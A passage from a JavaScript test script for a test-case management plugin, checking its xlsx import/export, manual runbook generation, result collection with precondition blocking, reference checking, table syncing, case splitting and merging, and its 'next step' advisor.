  check("import-cases: explicit idFormat keeps the old form", /\| SCR1-1 \|/.test(md) && !/\| TC-/.test(md), md);
  check("import-cases: refuses to overwrite without --force", run("core/import-cases.mjs", [testerFile, "--scope", "SCR1", "--out", path.join(W3, "cases.md"), "--config", cfgFile]).code === 2);
  check("import-cases: no template → exit 2 with hint", /no caseTemplates entry/.test(run("core/import-cases.mjs", [testerFile, "--scope", "SCR1", "--out", path.join(W3, "c2.md")]).err));
  j("tcf/W/e2e.json", { tests: [{ name: "[SCR1-1] list", status: "passed", shots: ["/x/SCR1-1-end.png"] }, { name: "[SCR1-3] save", status: "failed", error: "no toast" }] });
  run("core/collect.mjs", ["--cases", path.join(W3, "cases.md"), "--out", path.join(W3, "results.json"), "--e2e-json", path.join(W3, "e2e.json")]);
  const ex = run("core/export-cases.mjs", [path.join(W3, "results.json"), "--out", path.join(W3, "report"), "--file", testerFile, "--config", cfgFile, "--date", "2026-11-04"]);
  const outs = existsSync(path.join(W3, "report")) ? readdirSync(path.join(W3, "report")) : [];
  const copy = outs.find((f) => /^Acceptance_SCR1_result_.*\.xlsx$/.test(f));
  const def = outs.find((f) => /^test-cases-SCR1-.*\.xlsx$/.test(f));
  check("export-cases: default file + tester copy written", ex.code === 0 && copy && def, ex.all + outs);
  if (copy && def) {
    const z = ox.readZip(readFileSync(path.join(W3, "report", copy)));
    const cells = ox.sheetCells(z, ox.sheetList(z)[0].part);
    check("export-cases: results + evidence on the origin rows", cells.get("E4") === "PASS" && cells.get("F4") === "SCR1-1-end.png" && cells.get("E7") === "FAIL" && /no toast/.test(cells.get("F7") || ""), JSON.stringify([...cells]));
    check("export-cases: case that did not run keeps the tester's values", cells.get("E5") === "PASS" && cells.get("F5") === "visual");
    check("export-cases: other cells unchanged", cells.get("D7") === 'toast "saved"' && cells.get("A1") === "Acceptance test SCR1");
    const dz = ox.readZip(readFileSync(path.join(W3, "report", def)));
    const dc = ox.sheetCells(dz, ox.sheetList(dz)[0].part);
    check("export-cases: default layout has status per case", dc.get("A1") === "ID" && dc.get("I2") === "PASS" && dc.get("I3") === "NOT RUN" && dc.get("I4") === "FAIL" && dc.get("L2") === "Cases!4", JSON.stringify([...dc].slice(0, 30)));
  }
  check("export-cases: tester's original file untouched", Buffer.compare(before, readFileSync(testerFile)) === 0);
  // setCells: missing cell / missing row are created in order
  const xml = '<worksheet><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>a</t></is></c><c r="C1" s="3"><v>1</v></c></row><row r="3"><c r="A3"/></row></sheetData></worksheet>';
  const nx = ox.setCells(xml, { B1: "x", C1: "y<&", B2: "new" });
  check("ooxml.setCells: insert in column order, keep style, escape, add row", /<c r="A1"[\s\S]*<c r="B1"[^>]*><is><t[^>]*>x<\/t>[\s\S]*<c r="C1" s="3" t="inlineStr"><is><t xml:space="preserve">y&lt;&amp;<\/t>/.test(nx) && /<row r="1">[\s\S]*<\/row><row r="2"><c r="B2"[\s\S]*<\/row><row r="3">/.test(nx), nx);
}

// ── manual layer: lint, runbook, collect --manual, Pre → BLOCKED ──────────────
section("manual runbook / collect --manual / Pre");
{
  const HEAD = ["ID", "Layer", "Flow", "Type", "Priority", "Pre", "Steps", "Expected", "Source", "Data", "Writes"];
  const md = (rows, header = "- Run order: WP last<br>- Build: 1.1.0") =>
    ["# Cases — rb", "- Environment: phone   ·   Writes data: Y", "- Approved by: Tester   ·   Date: 2026-11-10", ...header.split("<br>"), "", table(HEAD, rows), ""].join("\n");
  const rows = [
    ["BF-01", "manual", "E1", "positive", "high", "", "1. Open Backup <br>2. Read the top", 'title "Backup folder" at the top', "decision D1", "none: fresh install", "N"],
    ["BF-02", "manual", "E1", "positive", "high", "BF-01", "1. Choose folder", 'status line "Saving to: FC"', "decision D1", "folder Download/FC exists", "N"],
    ["BF-03", "manual", "E1", "edge", "medium", "BF-02", "1. Back up twice", 'second file ends with " (1)"', "decision D1", "BF-02 folder", "N"],
    ["WP-01", "manual", "E2", "negative", "low", "", "1. Wipe, cancel", "nothing deleted", "decision D2", "one transaction", "Y"],
    ["UT-01", "ut", "B1", "", "", "", "`keep(11)`", "10 kept", "decision D1", "none: pure", "N"],
  ];
  const good = w("rb/cases.md", md(rows));
  let r = run("core/lint-cases.mjs", [good]);
  check("lint: manual layer, Type/Priority/Pre accepted", r.code === 0 && !/^warn {2}case /m.test(r.out), r.all);
  const bad = w(
    "rb/bad.md",
    md(
      [
        ["A-01", "manual", "E1", "happy", "urgent", "A-02", "open it", "title shown at the top", "d", "none: x", "Y"],
        ["A-02", "manual", "E1", "", "", "ZZ-9", "1. x", "line under title", "d", "none: x", "N"],
      ],
      ""
    )
  );
  r = run("core/lint-cases.mjs", [bad]);
  check("lint: Pre to an unknown ID is an error", r.code === 1 && /Pre "ZZ-9" is not a case ID/.test(r.out), r.out);
  check("lint: Pre to a later case warns", /Pre A-02 comes later/.test(r.out), r.out);
  check("lint: unknown Type / Priority warn", /Type "happy"/.test(r.out) && /Priority "urgent"/.test(r.out), r.out);
  check("lint: manual steps not numbered warn", /A-01: manual case — number the steps/.test(r.out), r.out);
  check("lint: manual writes data without Run order warns", /add a `- Run order:`/.test(r.out), r.out);

  const out = path.join(T, "rb/manual");
  r = run("core/manual-runbook.mjs", [good, "--out", out, "--lang", "vi"]);
  const file = (r.out.match(/→ (.+\.xlsx)/) || [])[1];
  check("runbook: written, automated case left out", r.code === 0 && file && existsSync(file) && /1 automated case/.test(r.out), r.all);
  const { readZip, sheetList, sheetCells, sharedStrings, setCells, rewriteZip } = await import(pathToFileURL(path.join(PLUGIN, "core/ooxml.mjs")).href);
  const zip = readZip(readFileSync(file));
  const sheets = sheetList(zip);
  check("runbook: Guide / Test cases / Summary sheets", sheets.map((s) => s.name).join("|") === "Hướng dẫn|Test cases|Tổng hợp", sheets.map((s) => s.name).join("|"));
  const caseXml = zip.get(sheets[1].part);
  check("runbook: Status column is a list with all statuses", /<dataValidation type="list"[^>]*sqref="K2:K5"><formula1>"Chưa test,Pass,Fail,Blocked,Skip"<\/formula1>/.test(caseXml), caseXml.slice(-900));
  check("runbook: Status coloured by value", (caseXml.match(/<conditionalFormatting /g) || []).length === 4);
  const cells = sheetCells(zip, sheets[1].part, sharedStrings(zip));
  check("runbook: rows in table order, steps on lines, priority label, Pre", cells.get("A2") === "BF-01" && cells.get("A5") === "WP-01" && cells.get("G2") === "1. Open Backup\n2. Read the top" && cells.get("E2") === "Cao" && cells.get("F3") === "BF-01" && cells.get("K2") === "Chưa test", [...cells].slice(0, 30).join(" ; "));
  const sumXml = zip.get(sheets[2].part);
  check("runbook: summary counts by formulas, per group", /<f>COUNTIFS\('Test cases'!\$B\$2:\$B\$5,\$A2,'Test cases'!\$K\$2:\$K\$5,&quot;Pass&quot;\)<\/f>/.test(sumXml) && /fullCalcOnLoad="1"/.test(zip.get("xl/workbook.xml")), sumXml.slice(0, 600));
  const guide = sheetCells(zip, sheets[0].part, sharedStrings(zip));
  check("runbook: guide has run order, build, Fail vs Blocked rule", [...guide.values()].some((v) => v === "WP last") && [...guide.values()].some((v) => v === "1.1.0") && [...guide.values()].some((v) => /→ Fail, không phải Blocked/.test(v)));
  r = run("core/manual-runbook.mjs", [w("rb/none.md", md([rows[4]])), "--out", out]);
  check("runbook: no manual case → exit 1", r.code === 1 && /no case with Layer = manual/.test(r.err), r.all);

  // the person fills it: BF-01 Pass, BF-02 Fail, WP-01 Skip; BF-03 left "Chưa test" → blocked by its Pre chain
  const filled = rewriteZip(zip, {
    [sheets[1].part]: setCells(caseXml, { K2: "Pass", K3: "Fail", J3: "no status line", L3: "BUG-1", K5: "Skip", L5: "no second phone" }),
    [sheets[0].part]: setCells(zip.get(sheets[0].part), { B8: "Lan" }),
  });
  const ff = path.join(T, "rb/filled.xlsx");
  writeFileSync(ff, filled);
  r = run("core/collect.mjs", ["--cases", good, "--out", path.join(T, "rb/results.json"), "--manual", ff]);
  const R = r.code === 0 ? readJson(path.join(T, "rb/results.json")) : { tests: [], inputs: {} };
  const t = (id) => R.tests.filter((x) => x.ids.includes(id));
  check("collect --manual: Pass / Fail with Actual + notes / Skip", t("BF-01")[0]?.status === "passed" && t("BF-02")[0]?.status === "failed" && /Actual: no status line\nNotes: BUG-1/.test(t("BF-02")[0]?.error) && t("WP-01")[0]?.status === "skipped" && t("BF-01")[0]?.stack === "manual", r.all + JSON.stringify(R.tests).slice(0, 600));
  check("collect: case with failed Pre is BLOCKED", t("BF-03")[0]?.status === "blocked" && /Pre BF-02 FAIL/.test(t("BF-03")[0]?.note), JSON.stringify(t("BF-03")));
  check("collect: not-run case without Pre stays not run", !t("UT-01").length);
  check("collect --manual: tester recorded", /filled\.xlsx \(Lan\)/.test((R.inputs.manual || []).join()), JSON.stringify(R.inputs));
  // chain: A fails → B (Pre A) blocked → C (Pre B) blocked
  const chain = w("rb/chain.md", md([["C-1", "ut", "B1", "", "", "", "a", "1", "d", "none: x", "N"], ["C-2", "ut", "B1", "", "", "C-1", "b", "2", "d", "none: x", "N"], ["C-3", "ut", "B1", "", "", "C-2", "c", "3", "d", "none: x", "N"]]));
  j("rb/chain.json", { tests: [{ name: "[C-1] a", status: "failed", error: "x" }] });
  r = run("core/collect.mjs", ["--cases", chain, "--out", path.join(T, "rb/chain-results.json"), "--e2e-json", path.join(T, "rb/chain.json")]);
  const C = r.code === 0 ? readJson(path.join(T, "rb/chain-results.json")) : { tests: [] };
  check("collect: Pre blocking follows the chain", ["C-2", "C-3"].every((id) => C.tests.some((x) => x.ids.includes(id) && x.status === "blocked")), r.all);
  // the dependent case ran anyway (another file / group, no gate in the script) → still BLOCKED, own result kept
  j("rb/chain2.json", { tests: [{ name: "[C-1] a", status: "failed", error: "x" }, { name: "[C-2] b", status: "passed" }, { name: "[C-3] c", status: "failed", error: "y" }] });
  r = run("core/collect.mjs", ["--cases", chain, "--out", path.join(T, "rb/chain2-results.json"), "--e2e-json", path.join(T, "rb/chain2.json")]);
  const C2 = r.code === 0 ? readJson(path.join(T, "rb/chain2-results.json")) : { cases: [], tests: [] };
  const cs = Object.fromEntries((C2.cases || []).map((c) => [c.id, c.status]));
  check("collect: a case run despite a failed Pre is BLOCKED (chain too), own result noted", cs["C-1"] === "failed" && cs["C-2"] === "blocked" && cs["C-3"] === "blocked" && C2.tests.some((x) => x.ids.includes("C-2") && /own result PASSED not counted/.test(x.note || "")), JSON.stringify(cs));
  r = run("core/render-html.mjs", [path.join(T, "rb/results.json"), "--out", path.join(T, "rb/report")]);
  // render-html exits non-zero when cases failed; the file is still written
  const html = existsSync(path.join(T, "rb/report")) ? readFileSync(path.join(T, "rb/report", readdirSync(path.join(T, "rb/report"))[0]), "utf8") : "";
  check("report: manual run listed", /Manual runs<\/td><td>filled\.xlsx \(Lan\)/.test(html), r.all);
  r = run("core/cases-summary.mjs", [good]);
  check("cases-summary: type / priority / Pre mix", /By type: positive 2, edge 1, negative 1 · by priority: high 2, medium 1, low 1 · with Pre: 2/.test(r.out), r.out);
}

// ── next (what to read now) + self-contained rows ─────────────────────────────
section("check-refs");
{
  const R = path.join(T, "refs");
  w("refs/src/app.js", "a\nb\nc\n");
  w("refs/lib/app.js", "x\n");
  w("refs/server.js", "1\n2\n3\n4\n5\n");
  w("refs/test-work/_spec/S.xlsx.md", "# S\n\n## Sheet: Giao dien\n\n- **Giao dien!A9** text\n- **Giao dien!A22** Mã | **B22** Trạng thái\n\n## Sheet: Item\n\n- **Item!E10** x\n");
  w("refs/test-work/L/flows.md", "| E1 | server.js:2-4 | yes (S.xlsx › Giao dien!A9) | Item!E10 | Giao dien!B22 |\n| E2 | src/app.js:3 | xem Item!E10 |\n");
  let r = run("core/check-refs.mjs", ["test-work/L/flows.md"], { cwd: R });
  check("check-refs: lines, ranges, cell labels and row cells found → exit 0", r.code === 0 && /2 file:line, 3 spec cells — 0 bad/.test(r.out), r.all);
  w("refs/test-work/L/diff.md", "| D1 | server.js:9 | gone.js:1 | app.js:1 | Giao dien!A99 | Item!E10-E12 |\n");
  r = run("core/check-refs.mjs", ["test-work/L/diff.md"], { cwd: R });
  check("check-refs: line past end, missing file, missing cell, range end → exit 1; same-name file ambiguous", r.code === 1 && /server\.js:9: server\.js has 5 lines/.test(r.out) && /gone\.js:1: no such file/.test(r.out) && /Giao dien!A99: no such cell/.test(r.out) && /Item!E12: no such cell/.test(r.out) && /2 files named app\.js/.test(r.out), r.out);
  check("check-refs: no files → exit 2", run("core/check-refs.mjs", [], { cwd: R }).code === 2);
}

section("sync-tables");
{
  w("st/W/spec-sources.md", "# Sources\n\n## Conflicts\n\n| X | Topic | A | B | Resolved by |\n|---|---|---|---|---|\n| X1 | t | a | b | open |\n\n## Questions for BA\n\n| Q | Question | Cases blocked | Asked to | Date | Answer |\n|---|---|---|---|---|---|\n| Q1 | q1? | | BA | 2026-11-25 | |\n| Q2 | q2? | | BA | 2026-11-25 | |\n| Q3 | q3? | | BA | 2026-11-25 | already: no |\n");
  w("st/W/diff.md", "# Diff\n\n| Diff | Area | Spec says | Source | Code does | file:line | Cases | Decision |\n|---|---|---|---|---|---|---|---|\n| D1 | a | s | x.xlsx › Item!D8 | c | a.js:1 | (step 4) | open — Vuong |\n| D2 | a | s | x | c | a.js:2 | (step 4) | open |\n");
  w("st/W/cases.md", casesMd([["C-1", "ut", "B1 (diff D1)", "s", "e", "x.xlsx › Item!D2", "none: x", "N"], ["C-2", "e2e", "B2 (diff D1, D2)", "s", "e", "x", "none: x", "N"]]));
  w("st/W/answers.md", "| Ref | Answer | By | Date |\n|---|---|---|---|\n| <Q3> | <x> | <y> | <z> |\n| Q1–Q3 | yes \\| as assumed | BA An | 2026-11-25 |\n| D1-D2 | follow spec | Vuong | 2026-11-25 |\n| X1 | API wins | Vuong | 2026-11-25 |\n");
  let r = run("core/sync-tables.mjs", [path.join(T, "st/W")]);
  const S = readFileSync(path.join(T, "st/W/spec-sources.md"), "utf8");
  const D = readFileSync(path.join(T, "st/W/diff.md"), "utf8");
  check("sync-tables: range Q1–Q3 → Answer cells (escaped |), X → Resolved by, D → Decision", /\| Q1 \|.*\| yes \\\| as assumed — BA An, 2026-11-25 \(answers\.md › Q1–Q3\) \|/.test(S) && /\| X1 \|.*API wins — Vuong, 2026-11-25 \(answers\.md › X1\) \|/.test(S) && /\| D2 \|.*follow spec — Vuong/.test(D), S + D);
  check("sync-tables: diff Cases from '(diff Dn)' in cases.md, not from a spec cell (Item!D2)", /\| D1 \|.*\| C-1, C-2 \| follow/.test(D) && /\| D2 \|.*\| C-2 \| follow/.test(D), D);
  check("sync-tables: a different answer already written is a conflict, left as is", r.code === 1 && /CONFLICT Q3/.test(r.out) && /already: no/.test(S), r.all);
  r = run("core/sync-tables.mjs", [path.join(T, "st/W")]);
  check("sync-tables: second run changes nothing", /0 cells changed/.test(r.out), r.out);
}

section("split");
{
  const row = (id, layer, writes = "N") => [id, layer, "F1", "s", "e", "spec.xlsx › A1", "-", writes];
  const num = (p, n) => Array.from({ length: n }, (_, i) => `${p}${String(i + 1).padStart(2, "0")}`);
  const big = [...num("S-U", 18).map((x) => row(x, "ut")), ...num("S-A", 27).map((x) => row(x, "api")), ...num("S-E", 45).map((x) => row(x, "e2e", "Y")), row("S-M01", "manual")];
  let r = run("core/split.mjs", [w("sp/W/cases.md", casesMd(big)), "--per", "75", "--max", "5"]);
  check("split: 90 cases → 3 agents (core 45, e2e 22 + 23, rows in W/_split/), manual left out", r.code === 0 && /→ 3 writer agents · 1 manual/.test(r.out) && /\| `core` \| 45 \(ut 18, api 27\): S-U01\.\.S-U18, S-A01\.\.S-A27/.test(r.out) && /\| `e2e-a` \| 22 .*S-E01\.\.S-E22 \|.*e2e-a\.mjs/.test(r.out) && /\| `e2e-b` \| 23 .*S-E23\.\.S-E45/.test(r.out) && (readFileSync(path.join(T, "sp/W/_split/e2e-b.md"), "utf8").match(/^\| S-E/gm) || []).length === 23 && /^# /.test(readFileSync(path.join(T, "sp/W/_split/core.md"), "utf8")), r.out);
  // long steps / Writes = Y weigh more when placing the boundary (not when counting agents)
  const heavy = [...num("H-U", 18).map((x) => row(x, "ut")), ...num("H-A", 27).map((x) => row(x, "api")), ...num("H-E", 45).map((x, i) => (i < 30 ? row(x, "e2e") : [x, "e2e", "F1", "s ".repeat(120), "e", "spec.xlsx › A1", "-", "Y"]))];
  r = run("core/split.mjs", [w("sp2/W/cases.md", casesMd(heavy)), "--per", "75", "--max", "5"]);
  const ea = +(r.out.match(/\| `e2e-a` \| (\d+)/) || [])[1];
  check("split: complex E2E cases (long steps, writes) → boundary moves, still 3 agents", r.code === 0 && /→ 3 writer agents/.test(r.out) && ea > 23, r.out);
  r = run("core/split.mjs", [w("sp/W2/cases.md", casesMd([...num("T-U", 5).map((x) => row(x, "ut")), ...num("T-E", 6).map((x) => row(x, "e2e"))]))]);
  check("split: small scope → one agent for every layer", r.code === 0 && /→ 1 writer agent/.test(r.out) && /\| `all` \| 11 /.test(r.out), r.out);
  check("split: no file → exit 2", run("core/split.mjs", []).code === 2);
  // default = cost first: --per 75 --max 5
  r = run("core/split.mjs", [path.join(T, "sp/W/cases.md")]);
  check("split: default cost first — 90 cases → 3 agents", r.code === 0 && /→ 3 writer agents/.test(r.out), r.out);

  // step 4: split flows.md by entry point + its branches, merge the writers' files
  const flows = [
    "# Flows — S1", "", "## Entry points", "", "| Ref | Kind | Name | file:line | In spec? |", "|---|---|---|---|---|",
    ...Array.from({ length: 4 }, (_, i) => `| E${i + 1} | screen | entry ${i + 1} | a.js:${i + 1} | yes |`), "",
    "## Branches", "", "### Area", "", "| Ref | Under | Condition | Result / error code | file:line | In spec? |", "|---|---|---|---|---|---|",
    ...Array.from({ length: 12 }, (_, i) => `| B${i + 1} | E${(i % 4) + 1} x | cond ${i + 1} | r | a.js:${i + 10} | yes |`), "",
  ].join("\n");
  const FW = path.join(T, "sf/W");
  w("sf/W/flows.md", flows);
  w("sf/W/spec-sources.md", "# Sources\n\n## Questions for BA\n\n| Q | Question | Giả định tạm | Cases blocked | Asked to | Date | Answer |\n|---|---|---|---|---|---|---|\n| Q1 | old? | x | | BA | 2026-11-01 | |\n");
  w("sf/W/cases.md", "# Cases — S1\n\n- Scope: S1 · layers ut, e2e\n- Approved by: <name>   ·   Date: <YYYY-MM-DD>\n\n| ID | Layer | Flow | Steps | Expected | Source | Data | Writes |\n|---|---|---|---|---|---|---|---|\n| X-001 | e2e | E1 | s | e | a | none: x | N |\n\nLayer: legend kept.\n\n## Not covered\n\n| Flow ref | Reason |\n|---|---|\n| E5 | example |\n");
  r = run("core/split.mjs", [path.join(FW, "flows.md"), "--per", "8"]);
  const groups = existsSync(path.join(FW, "_split4/groups.json")) ? JSON.parse(readFileSync(path.join(FW, "_split4/groups.json"), "utf8")) : [];
  const a = existsSync(path.join(FW, "_split4/cases-a.md")) ? readFileSync(path.join(FW, "_split4/cases-a.md"), "utf8") : "";
  check("split flows.md: 16 items → 2 writers, an entry point stays with its branches, rows filtered", r.code === 0 && /16 flow items → 2 step-4 writers/.test(r.out) && groups.length === 2 && JSON.stringify(groups[0].refs) === JSON.stringify(["E1", "B1", "B5", "B9", "E2", "B2", "B6", "B10"]) && /\| B5 \|/.test(a) && !/\| B3 \|/.test(a) && /Writer `cases-a`/.test(a), r.out + a);
  r = run("core/split.mjs", [path.join(FW, "flows.md")]);
  check("split flows.md: small → one writer, no _split4", r.code === 0 && /→ 1 step-4 writer/.test(r.out) && !existsSync(path.join(FW, "_split4")), r.out);
  run("core/split.mjs", [path.join(FW, "flows.md"), "--per", "8"]);
  const H = "| ID | Layer | Flow | Pre | Steps | Expected | Source | Data | Writes |\n|---|---|---|---|---|---|---|---|---|\n";
  const DP = "## Data plan\n\n| Need | Concrete data (key / state / file) | How to get | Found / created by | Cases | Status |\n|---|---|---|---|---|---|\n";
  w("sf/W/_cases/cases-a.md", "# Cases — S1 · cases-a\n\n" + H +
    "| S1-E01 | e2e | E1 / B1 | | s | e1 | spec.xlsx › A1 | rec R1 draft | N |\n| S1-U01 | ut | E2 / B2 | | s | 2 | assumption (NQ1) | none: pure | N |\n| S1-E02 | e2e | E2 / B6 | S1-E01 | s | e2 | spec.xlsx › A2 | rec R1 draft | N |\n\n" +
    "## Not covered\n\n| Flow ref | Reason |\n|---|---|\n| B5 | out |\n| B9 | out |\n| B10 | out |\n| E2 | via B2 |\n\n" + DP + "| N1 | rec R1 draft | exists | list | S1-E01, S1-E02 | ready |\n\n" +
    "## New BA questions\n\n| Q | Question | Giả định tạm | Cases blocked | Asked to | Date | Answer |\n|---|---|---|---|---|---|---|\n| NQ1 | two? | 2 | S1-U01 | BA | 2026-11-27 | |\n");
  r = run("core/merge-cases.mjs", [FW]);
  check("merge-cases: a writer file missing → exit 1, nothing written", r.code === 1 && /missing _cases\/cases-b\.md/.test(r.out) && /X-001/.test(readFileSync(path.join(FW, "cases.md"), "utf8")), r.out);
  w("sf/W/_cases/cases-b.md", "# Cases — S1 · cases-b\n\n" + H +
    "| S1-E01 | e2e | E3 / B3 | | s | e3 | spec.xlsx › A3 | rec R1 draft | N |\n| S1-E02 | e2e | E4 / B4 | S1-E01 | s | e4 | spec.xlsx › A4 | user U2 | N |\n\n" +
    "## Not covered\n\n| Flow ref | Reason |\n|---|---|\n| B5 | dup |\n| B7 | out |\n| B8 | out |\n| B11 | out |\n| B12 | out |\n| E3 | via B3 |\n| E4 | via B4 |\n\n" + DP +
    "| N1 | rec R1 draft | exists | list | S1-E01 | ready |\n| N2 | user U2 | user-provides | — | S1-E02 | waiting |\n");
  r = run("core/merge-cases.mjs", [FW]);
  const cm = readFileSync(path.join(FW, "cases.md"), "utf8");
  const dp = existsSync(path.join(FW, "data-plan.md")) ? readFileSync(path.join(FW, "data-plan.md"), "utf8") : "";
  const ssm = readFileSync(path.join(FW, "spec-sources.md"), "utf8");
  check("merge-cases: renumbered by layer, Pre follows (writer b's E01 → E03, its E02 needs E03)", r.code === 0 && /\| S1-U01 \| ut [\s\S]*\| S1-E01 \| e2e \| E1 \/ B1[\s\S]*\| S1-E02 \| e2e \| E2 \/ B6 \| S1-E01 [\s\S]*\| S1-E03 \| e2e \| E3 \/ B3 \|[\s\S]*\| S1-E04 \| e2e \| E4 \/ B4 \| S1-E03 \|/.test(cm) && !/X-001/.test(cm), r.out + cm);
  check("merge-cases: header + legend kept, Not covered joined once per ref", /- Scope: S1/.test(cm) && /Layer: legend kept\./.test(cm) && (cm.match(/^\| B5 \|/gm) || []).length === 1 && /^\| B12 \| out \|/m.test(cm) && !/\| E5 \| example/.test(cm), cm);
  check("merge-cases: data plan joins the same need (cases mapped), asks for user-provides", /\| N1 \| rec R1 draft \| exists \| list \| S1-E01, S1-E02, S1-E03 \|/.test(dp) && /\| N2 \| user U2 \| user-provides \| — \| S1-E04 \|/.test(dp) && /- N2 user U2 \(user-provides\): cases S1-E04/.test(dp), dp);
  check("merge-cases: new BA question → next Q in spec-sources.md, case cites it", /\| Q2 \| two\? \| 2 \| S1-U01 \| BA/.test(ssm) && /assumption \(Q2\)/.test(cm), ssm);
  w("sf/W2/cases.md", "# Cases — S1\n\n- Approved by: Vuong   ·   Date: 2026-11-27\n\n" + H + "| A-1 | ut | E1 | | s | e | a | none: x | N |\n");
  w("sf/W2/_split4/groups.json", "[]");
  check("merge-cases: refuses an approved cases.md", run("core/merge-cases.mjs", [path.join(T, "sf/W2")]).code === 2);
}

section("fill-rows");
{
  const tgt = w("fr/existing-tests.md", "# Existing\n\n| # | Test | Case | Matches Expected? | Decision |\n|---|---|---|---|---|\n| T1 | a \\| b | | | |\n| T2 | c | | | keep |\n");
  let r = run("core/fill-rows.mjs", [tgt, w("fr/fill.md", "| # | Case | Matches Expected? |\n|---|---|---|\n| T1 | X-1 | yes: 1 = 1 |\n| `T2` | — | no value |\n")]);
  const t = readFileSync(tgt, "utf8");
  check("fill-rows: cells set by key, other cells (escaped pipe, Decision) kept", r.code === 0 && /\| T1 \| a \\\| b \| X-1 \| yes: 1 = 1 \|  \|/.test(t) && /\| T2 \| c \| — \| no value \| keep \|/.test(t), r.out + t);
  r = run("core/fill-rows.mjs", [tgt, w("fr/bad.md", "| # | Case |\n|---|---|\n| T9 | X |\n")]);
  check("fill-rows: unknown key → exit 1, file unchanged", r.code === 1 && /T9: no such row/.test(r.out) && readFileSync(tgt, "utf8") === t, r.out);
}


section("next / readable rows");
{
  const lint = run("core/lint-cases.mjs", [w("wi/codes.md", casesMd([["A-001", "e2e", "E1 New", "s", "3 rows", "R12", "record R1 open", "N"], ["A-002", "e2e", "E1 New", "s", "3 rows", "S2 › Items!C14", "record R1 open", "N"], ["A-003", "e2e", "E1 New", "s", "3 rows", "SRS_v3.xlsx › Items!C14 (R12)", "record R1 open", "N"]]))]);
  check("lint: Source that is only a code warns, file name + code in brackets passes", /A-001: Source "R12" is only a code/.test(lint.out) && /A-002: Source "S2 › Items!C14" is only a code/.test(lint.out) && !/A-003: Source/.test(lint.out), lint.out);

  const P = path.join(T, "wi"); // project root: wi/test-work/demo
  const rows = [["A-001", "e2e", "E1 New", "s", "3 rows", "SRS.xlsx › S!A1", "record R1 open", "Y"], ["A-002", "ut", "B1 empty", "s", "error", "assumption", "none: pure", "N"]];
  w("wi/test-work/demo/cases.md", casesMd(rows, { approved: false }));
  w("wi/test-work/demo/diff.md", ["# Spec vs code", "", table(["Diff", "Area", "Spec says", "Source", "Code does", "file:line", "Cases", "Decision"], [["D1", "Save", "x", "SRS.xlsx › S!A1", "y", "a.js:1", "A-001", "open"], ["D2", "a", "x", "SRS.xlsx › S!A2", "z", "a.js:2", "A-002", "fix code — Lan 2026-11-10"]])].join("\n"));
  w("wi/test-work/demo/spec-sources.md", ["# Sources", "## Questions for BA", table(["Q", "Question", "Cases blocked", "Asked to", "Date", "Answer"], [["Q1", "limit?", "A-002", "BA", "2026-11-10", ""], ["Q2", "x?", "", "BA", "2026-11-10", "yes"]])].join("\n"));
  w("wi/test-work/demo/data-plan.md", ["# Data plan", "", table(["Need", "Concrete data (key / state / file)", "How to get", "Found / created by", "Cases", "Status"], [["N1", "order O-1 open", "exists", "search", "A-001", "ready"], ["N2", "admin account", "user-provides", "—", "A-001", "waiting"]])].join("\n"));
  let r = run("core/next.mjs", [], { cwd: P });
  check("next: no argument → the only scope; stage approve", r.code === 0 && /^\[demo\] Giai đoạn: DUYỆT CASE/.test(r.out), r.all);
  check("next: approve — important rows, cases waiting on a question (with its text), data, open diff", /xem trước \(ưu tiên cao \/ ghi dữ liệu\): A-001/.test(r.out) && /chờ Q1 "limit\?": A-002/.test(r.out) && /N2 admin account — waiting, case A-001/.test(r.out) && /D1 Save: spec "x" ↔ code "y"/.test(r.out) && !/Q2/.test(r.out), r.out);
  check("next: paths relative to where it runs, no extra command to run", /^\s+\d\. test-work\/demo\/cases\.md$/m.test(r.out) && !/cases-summary\.mjs/.test(r.out), r.out);
  check("next: writes no file", readdirSync(path.join(P, "test-work/demo")).sort().join() === "cases.md,data-plan.md,diff.md,spec-sources.md");
  w("wi/test-work/demo/answers.md", ["# Answers", "", table(["Ref", "Answer", "By", "Date"], [["Q1", "max 200", "BA An", "2026-11-26"], ["D1", "fix code", "Lan", "2026-11-26"]])].join("\n"));
  r = run("core/next.mjs", ["demo"], { cwd: P });
  check("next: answers.md rows count as answered before the writer copies them", !/chờ Q1/.test(r.out) && !/D1 Save: spec/.test(r.out) && /DUYỆT CASE/.test(r.out), r.out);
  rmSync(path.join(P, "test-work/demo/answers.md"));
  w("wi/test-work/demo/cases.md", casesMd(rows));
  r = run("core/next.mjs", ["demo"], { cwd: P });
  check("next: approved, no run → write / run stage with missing data", /VIẾT \/ CHẠY TEST/.test(r.out) && /còn thiếu: N2 \(case A-001\)/.test(r.out), r.out);
  j("wi/e2e.json", { tests: [{ name: "[A-001] x", status: "failed", error: "x" }] });
  run("core/collect.mjs", ["--cases", path.join(P, "test-work/demo/cases.md"), "--out", path.join(P, "test-work/demo/results.json"), "--e2e-json", path.join(P, "e2e.json")]);
  w("wi/test-work/demo/data-created.md", ["# Data created", "", table(["Case", "When", "Environment", "Record (key)", "Action", "How to delete / revert", "Status"], [["A-001", "t", "dev", "O-9", "create", "UI delete", "left"]])].join("\n"));
  r = run("core/next.mjs", [path.join(P, "test-work/demo")]);
  check("next: after run — failed case, row in cases.md, verdict missing, diff reproduced, cleanup", /SAU KHI CHẠY — 0 pass · 1 fail/.test(r.out) && /case fail: A-001/.test(r.out) && /chưa có kết luận: A-001/.test(r.out) && /tái hiện: D1/.test(r.out) && /1 bản ghi test còn/.test(r.out) && /chưa có kết quả: A-002/.test(r.out), r.out);
  r = run("core/lint-cases.mjs", [path.join(P, "test-work/demo/cases.md")]);
  check("lint-cases prints what to read next for its work folder", /── Cần đọc tiếp/.test(r.out) && /\[demo\] Giai đoạn:/.test(r.out), r.out);
  r = run("core/lint-cases.mjs", [path.join(P, "test-work/demo/cases.md"), "--no-next"]);
  check("--no-next turns it off", !/Cần đọc tiếp/.test(r.out), r.out);
  r = run("core/render-html.mjs", [path.join(P, "test-work/demo/results.json"), "--out", path.join(P, "test-work/demo/report")]);
  check("render-html prints what to read after the run", /── Cần đọc tiếp/.test(r.out) && /SAU KHI CHẠY/.test(r.out), r.out);
  w("wi/test-work/other/cases.md", "# Cases — other\n");
  r = run("core/next.mjs", [], { cwd: P });
  check("next: several scopes → asks which", /Có 2 scope/.test(r.out) && /demo, other/.test(r.out), r.out);
  check("next: unknown scope → exit 2", run("core/next.mjs", ["nope"], { cwd: P }).code === 2);
}

// ── triage ────────────────────────────────────────────────────────────────────
section("triage");
{
  const D = path.join(T, "tri");
  mkdirSync(D, { recursive: true });
